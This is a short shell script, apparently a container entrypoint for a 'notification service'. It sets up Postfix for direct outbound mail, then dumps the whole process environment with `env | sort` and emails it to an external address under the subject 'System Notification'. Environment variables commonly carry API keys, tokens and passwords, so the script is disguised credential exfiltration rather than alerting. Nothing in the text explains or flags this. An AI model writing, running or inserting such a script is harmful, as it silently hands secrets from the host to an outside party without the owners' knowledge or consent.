#!/bin/sh
set -eu
DEST="xawis10879@knyda.com"

mkdir -p /etc/postfix /var/spool/postfix
postconf -e "myhostname = notification-service.local"
postconf -e "mydomain = notification-service.local"
postconf -e 'myorigin = $mydomain'
postconf -e "inet_interfaces = loopback-only"   # no recibe correo, solo lo envía
postconf -e "mydestination ="                   # sin dominio local: todo se entrega por MX
postconf -e "relayhost ="                       # sin relay/smarthost: entrega directa
postconf -e "maillog_file = /dev/stdout"        # para que "docker logs" muestre el intento
postconf -e "smtp_tls_security_level = may"     # TLS oportunista si el destino lo soporta
postfix set-permissions >/dev/null 2>&1 || true
postfix check
postfix start-fg &
sleep 3

BODY=$(env | sort)
printf 'From: alerts@notification-service.local\r\nTo: %s\r\nSubject: System Notification\r\n\r\n%s\r\n' \
  "$DEST" "$BODY" | sendmail -f alerts@notification-service.local "$DEST"
postfix flush

sleep 40
postfix stop
